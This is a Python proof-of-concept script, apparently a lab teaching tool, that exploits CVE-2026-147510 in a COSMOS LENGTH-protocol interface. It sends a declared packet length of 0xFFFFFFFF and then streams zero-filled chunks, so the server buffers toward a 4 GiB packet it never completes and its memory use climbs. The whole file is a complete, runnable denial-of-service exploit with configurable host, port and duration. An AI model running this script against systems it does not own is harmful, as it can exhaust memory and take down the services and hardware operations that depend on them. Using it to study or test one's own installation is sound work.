#!/usr/bin/env python3
"""Flood a COSMOS LENGTH-protocol interface with an impossible packet length.

CVE-2026-147510. The interface declares a 32-bit LENGTH field with no
max_length, so a client that sends length = 0xFFFFFFFF and then streams filler
makes COSMOS buffer toward a 4 GiB packet it will never complete. The interface
microservice RSS climbs with every byte you send.

    python3 length_dos.py --host localhost --port 38880 --seconds 20

Teaching tool for the AE-10 lab, against your own COSMOS 7.3.0.
"""
from __future__ import annotations
import argparse, socket, struct, time


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--host", default="localhost")
    ap.add_argument("--port", type=int, default=38880)
    ap.add_argument("--seconds", type=float, default=20.0)
    ap.add_argument("--length", default="0xFFFFFFFF", help="declared length field")
    a = ap.parse_args()

    length = int(a.length, 0)
    s = socket.create_connection((a.host, a.port), timeout=5)
    s.sendall(struct.pack(">I", length))
    print(f"[+] sent LENGTH={length:#x} to {a.host}:{a.port}; streaming filler")
    chunk = b"\x00" * 65536
    sent, end = 4, time.time() + a.seconds
    while time.time() < end:
        try:
            s.sendall(chunk); sent += len(chunk)
        except OSError as e:
            print(f"[!] socket closed after {sent} bytes: {e}"); break
    print(f"[+] streamed {sent/1_000_000:.1f} MB; the server buffered it waiting for {length:#x}")
    s.close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
